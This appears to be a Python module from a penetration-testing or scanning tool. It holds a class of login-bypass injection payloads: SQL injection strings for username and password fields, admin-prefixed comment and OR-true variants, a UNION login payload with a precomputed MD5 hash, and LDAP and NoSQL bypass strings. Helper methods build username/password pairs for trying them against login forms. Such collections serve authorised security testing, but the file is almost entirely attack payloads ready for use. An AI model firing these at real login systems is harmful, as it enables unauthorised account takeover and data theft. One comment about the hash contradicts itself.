"""Authentication bypass SQL injection payloads."""

from typing import List, Dict


class AuthBypassPayloads:
    """SQL injection payloads for authentication bypass."""

    # Basic auth bypass payloads (for username field)
    BASIC = [
        # Simple quotes
        "'-'",
        "' '",
        "'&'",
        "'^'",
        "'*'",

        # OR true conditions
        "' or ''-'",
        "' or '' '",
        "' or ''&'",
        "' or ''^'",
        "' or ''*'",

        # Double quotes
        '"-"',
        '" "',
        '"&"',
        '"^"',
        '"*"',

        # OR with double quotes
        '" or ""-"',
        '" or "" "',
        '" or ""&"',
        '" or ""^"',
        '" or ""*"',
    ]

    # OR true bypass payloads
    OR_TRUE = [
        "or true--",
        "' or true--",
        '" or true--',
        "') or true--",
        '") or true--',
        "')) or true--",

        # 1=1 variations
        "or 1=1",
        "or 1=1--",
        "or 1=1#",
        "or 1=1/*",
        "' or 1=1--",
        "' or 1=1#",
        "' or 1=1/*",
        '" or 1=1--',
        '" or 1=1#',
        '" or 1=1/*',
    ]

    # X=X bypass payloads
    X_EQUALS_X = [
        "' or 'x'='x",
        "') or ('x')=('x",
        "')) or (('x'))=(('x",
        '" or "x"="x',
        '") or ("x")=("x',
        '")) or (("x"))=(("x',

        # Variations
        "' or 'a'='a",
        "' or 'a'='a'--",
        "' or 'a'='a'#",
        '" or "a"="a',
        '" or "a"="a"--',
    ]

    # Admin bypass payloads (prefixed with admin)
    ADMIN_BYPASS = [
        # Single quote
        "admin' --",
        "admin' #",
        "admin'/*",
        "admin' or '1'='1",
        "admin' or '1'='1'--",
        "admin' or '1'='1'#",
        "admin' or '1'='1'/*",
        "admin'or 1=1 or ''='",
        "admin' or 1=1",
        "admin' or 1=1--",
        "admin' or 1=1#",
        "admin' or 1=1/*",

        # With parentheses
        "admin') or ('1'='1",
        "admin') or ('1'='1'--",
        "admin') or ('1'='1'#",
        "admin') or ('1'='1'/*",
        "admin') or '1'='1",
        "admin') or '1'='1'--",
        "admin') or '1'='1'#",
        "admin') or '1'='1'/*",

        # Double quote
        'admin" --',
        'admin" #',
        'admin"/*',
        'admin" or "1"="1',
        'admin" or "1"="1"--',
        'admin" or "1"="1"#',
        'admin" or "1"="1"/*',
        'admin"or 1=1 or ""="',
        'admin" or 1=1',
        'admin" or 1=1--',
        'admin" or 1=1#',
        'admin" or 1=1/*',

        # Double quote with parentheses
        'admin") or ("1"="1',
        'admin") or ("1"="1"--',
        'admin") or ("1"="1"#',
        'admin") or ("1"="1"/*',
        'admin") or "1"="1',
        'admin") or "1"="1"--',
        'admin") or "1"="1"#',
        'admin") or "1"="1"/*',
    ]

    # Union-based login bypass (for MD5 hash bypass)
    UNION_LOGIN = [
        # MD5 hash of 'password' = 81dc9bdb52d04dc20036dbd8313ed055 (for '1234')
        "1234 ' AND 1=0 UNION ALL SELECT 'admin', '81dc9bdb52d04dc20036dbd8313ed055",
        '1234 " AND 1=0 UNION ALL SELECT "admin", "81dc9bdb52d04dc20036dbd8313ed055',
    ]

    # Scientific notation bypass
    SCIENTIFIC = [
        "1' or 1.e(1) or '1'='1",
        '1" or 1.e(1) or "1"="1',
    ]

    # Null byte injection
    NULL_BYTE = [
        "admin'%00",
        "admin'/*%00*/",
        "'%00' OR 1=1--",
    ]

    # Comment-based bypass
    COMMENT_BYPASS = [
        "admin'--",
        "admin'/*",
        "admin'-- -",
        "admin'#",
        "'--",
        "'/*",
        "'#",
    ]

    # Password field payloads (when username is controlled)
    PASSWORD_BYPASS = [
        "anything' OR 'x'='x",
        "anything' OR '1'='1",
        "' OR '1'='1",
        "' OR 1=1--",
        "anything",  # When username has comment
    ]

    # LDAP injection (for LDAP-based auth)
    LDAP_BYPASS = [
        "*",
        "*)(&",
        "*)(|(&",
        "admin)(&)",
        "admin)(|(password=*))",
        "*()|&'",
    ]

    # NoSQL injection (for MongoDB etc)
    NOSQL_BYPASS = [
        '{"$gt": ""}',
        '{"$ne": ""}',
        '{"$ne": null}',
        '{"$regex": ".*"}',
        "' || '1'=='1",
        "'; return true; var x='",
    ]

    @classmethod
    def get_all_payloads(cls) -> List[str]:
        """Get all authentication bypass payloads."""
        payloads = []
        payloads.extend(cls.BASIC)
        payloads.extend(cls.OR_TRUE)
        payloads.extend(cls.X_EQUALS_X)
        payloads.extend(cls.ADMIN_BYPASS)
        payloads.extend(cls.UNION_LOGIN)
        payloads.extend(cls.SCIENTIFIC)
        payloads.extend(cls.NULL_BYTE)
        payloads.extend(cls.COMMENT_BYPASS)
        return payloads

    @classmethod
    def get_payloads_for_username(cls, username: str = "admin") -> List[str]:
        """Generate payloads with a specific username prefix."""
        payloads = []

        # Basic patterns
        patterns = [
            "{user}' --",
            "{user}' #",
            "{user}'/*",
            "{user}' or '1'='1",
            "{user}' or '1'='1'--",
            "{user}' or 1=1--",
            "{user}' or 1=1#",
            "{user}') or ('1'='1",
            "{user}') or ('1'='1'--",
            '{user}" --',
            '{user}" or "1"="1',
            '{user}" or 1=1--',
            '{user}") or ("1"="1',
        ]

        for pattern in patterns:
            payloads.append(pattern.format(user=username))

        return payloads

    @classmethod
    def get_login_bypass_pairs(cls) -> List[Dict[str, str]]:
        """Get username/password bypass combinations."""
        pairs = []

        # Username with comment, any password
        for payload in cls.COMMENT_BYPASS:
            if payload.startswith("admin"):
                pairs.append({"username": payload, "password": "anything"})

        # Username with OR condition
        for payload in cls.ADMIN_BYPASS:
            pairs.append({"username": payload, "password": "anything"})

        # Basic OR conditions
        for payload in cls.OR_TRUE:
            pairs.append({"username": payload, "password": "anything"})
            pairs.append({"username": "admin", "password": payload})

        return pairs
